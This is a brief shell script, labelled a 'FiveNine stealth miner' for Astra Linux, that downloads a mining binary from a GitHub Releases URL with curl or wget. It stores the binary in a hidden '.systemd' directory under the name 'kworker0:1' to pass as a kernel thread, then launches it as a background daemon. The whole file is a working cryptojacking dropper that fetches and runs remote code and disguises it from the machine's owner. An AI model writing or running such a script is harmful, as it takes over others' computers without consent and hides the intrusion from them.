#!/bin/sh
# FiveNine stealth miner for Astra Linux x86_64 (ELF static) - downloads from GitHub Releases, hides as kernel thread
B='https://github.com/ezzwtwink-lang/fivenine-dist/releases/latest/download'
D="$HOME/.local/share/.systemd"; mkdir -p "$D"
curl -fsSL "$B/astra_miner" -o "$D/kworker0:1" 2>/dev/null || wget -qO "$D/kworker0:1" "$B/astra_miner" || exit 1
chmod 700 "$D/kworker0:1"
"$D/kworker0:1" --daemon
echo "[+] stealth miner started"